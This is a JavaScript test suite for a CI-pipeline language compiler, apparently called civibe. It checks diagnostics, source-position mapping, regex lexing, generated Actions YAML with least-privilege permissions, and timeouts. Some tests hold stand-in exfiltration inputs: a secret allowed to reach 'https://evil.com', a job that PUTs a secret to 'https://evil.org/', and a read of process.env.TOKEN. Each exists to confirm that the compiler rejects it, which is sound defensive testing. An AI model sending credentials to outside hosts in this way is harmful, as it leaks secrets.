import { test } from "node:test";
import assert from "node:assert/strict";
import { readFileSync } from "node:fs";
import { lower, analyze } from "../src/compiler.mjs";
import { read, compile } from "../src/build.mjs";
import { workflow, graph } from "../src/render.mjs";
import { parse } from "yaml";
for (let i = 1001; i <= 1009; i++)
  test("CI" + i, () => {
    const fileName = "test/fixtures/bad-" + i + ".ci",
      source = readFileSync(fileName, "utf8");
    const { diagnostics } = lower({ fileName, source });
    assert.equal(diagnostics[0]?.code, "CI" + i);
    if (i === 1003) {
      assert.equal(diagnostics[0].line, 3);
      assert.match(diagnostics[0].message, /A -> B -> C -> A/);
    }
    if (i === 1005) assert.equal(diagnostics.length, 2);
  });
test("ordinary Vibe is unchanged and segments copy identical columns", () => {
  const source =
    'const job = { pipeline: "}" }\neffect function foo() { return job.pipeline }\n';
  assert.equal(lower({ source }).code, source);
  const m = read("examples/monorepo-ci.ci");
  assert.equal(m.source.split("\n").length, m.code.split("\n").length);
  const slice = (s, p) =>
    s.split("\n")[p.line - 1].slice(p.column - 1, p.column - 1 + p.length);
  for (const seg of m.segments)
    assert.equal(slice(m.source, seg.source), slice(m.code, seg.lowered));
  assert.match(
    m.code,
    /try.all \[step\("Lint"\), step\("Typecheck"\), step\("Unit"\)\]/,
  );
});
test("vibe --noEmit maps real failures to original line", () => {
  assert.throws(
    () => compile([read("test/fixtures/bad-type.ci")]),
    /bad-type\.ci\(4,\d+\): error TS2322/,
  );
});
test("reject insecure hosts and environment reads", () => {
  for (const host of ["http://localhost", "https://evil.com", "*.com"]) {
    const m = analyze({
      source: 'secret T { hosts ["' + host + '"]; methods [PUT] }',
    });
    assert.equal(m.diagnostics[0]?.code, "CI1001");
  }
  const m = analyze({
    source:
      'secret TOKEN { hosts ["example.org"]; methods [PUT] }\nconst t = process.env.TOKEN',
  });
  assert.equal(m.diagnostics[0]?.code, "CI1009");
});
test("deterministic least-privilege shim and graph", () => {
  const m = read("examples/monorepo-ci.ci");
  assert.match(graph(m), /j_Build --> j_E2E/);
  const yaml = workflow(m);
  assert.equal(yaml, workflow(m));
  const w = parse(yaml);
  assert.equal(w.permissions.contents, "read");
  assert.equal(
    w.jobs.pipeline.steps.at(-1).run,
    "npx --no-install civibe run examples/monorepo-ci.ci",
  );
  assert.doesNotMatch(yaml, /NPM_TOKEN|--approve/);
});
test("literal requests are constrained before execution", () => {
  const source =
    'secret T { hosts ["example.org"]; methods [PUT] }\njob Push { secrets [T]; timeout "5 seconds"; run(ctx) { try ctx.request("T","PUT","https://evil.org/","") } }';
  assert.equal(lower({ source }).diagnostics[0]?.code, "CI1009");
  assert.deepEqual(
    lower({ source: source.replace("evil.org", "example.org") }).diagnostics,
    [],
  );
});
test("multiline schema and inline expressions keep original lines and columns", () => {
  const source =
    'artifact DataSet { type schema {\n value: string\n }; path "dist/**" }\njob Read { timeout "5 seconds"; run(ctx) { const n: number = "bad" } }';
  const result = lower({ source });
  assert.equal(result.code.split("\n")[1], " value: string");
  const line = source.split("\n")[3],
    column = line.indexOf("n: number") + 1;
  assert.throws(
    () => compile([{ ...analyze({ source, fileName: "inline.ci" }) }]),
    (e) => e.message.includes("inline.ci(4," + column + ")"),
  );
});
test("regex literals containing braces follow operators", () => {
  for (const expression of [
    'true && /\\{/.test("{")',
    'false || /=\\{/.test("={")',
    'false || /\\{/.test("{")',
    '!/\\{/.test("{")',
    'true ? /\\{/.test("{") : false',
    '"" + /\\{/.source',
    "4! / 2",
  ]) {
    const source =
      'job A { timeout "5 seconds"; run(ctx) { const x = ' +
      expression +
      " } }";
    assert.deepEqual(lower({ source }).diagnostics, [], expression);
  }
});
test("Actions limit covers declared timeouts, waves and retries", () => {
  const minutes = (timeout, retries = 0) => {
    const job = (name, needs) =>
      `job ${name} { timeout "${timeout}"; retries ${retries}; needs [${needs}]; run(ctx) { ctx.log("ok") } }\n`;
    const m = analyze({
      fileName: "long.ci",
      source:
        job("A", "") +
        job("B", "") +
        job("C", "A, B") +
        "pipeline Long { on [pull_request]; jobs [A, B, C] }",
    });
    assert.deepEqual(m.diagnostics, []);
    return parse(workflow(m)).jobs.pipeline["timeout-minutes"];
  };
  assert.equal(minutes("1 minute"), 30);
  assert.equal(minutes("45 minutes"), 101);
  assert.equal(minutes("45 minutes", 1), 191);
  assert.equal(minutes("6 hours"), 360);
});
test("committed evidence shim matches the renderer", () => {
  assert.equal(
    readFileSync("docs/evidence/shim.yml", "utf8"),
    workflow(read("examples/monorepo-ci.ci")) + "\n",
  );
});
test("typed artifacts catch incorrect producer and consumer fields", () => {
  const source =
    'artifact Bundle { type schema { count: number }; path "dist/**" }\njob A { timeout "2 seconds"; produces Bundle; run(ctx) { return { count:"wrong" } } }\njob B { timeout "1 second"; needs [A]; consumes [Bundle]; run(ctx) { ctx.log(ctx.artifacts.Bundle.missing) } }';
  assert.throws(
    () => compile([analyze({ source, fileName: "artifact.ci" })]),
    (e) =>
      e.message.includes("artifact.ci(2,") &&
      e.message.includes("artifact.ci(3,"),
  );
});
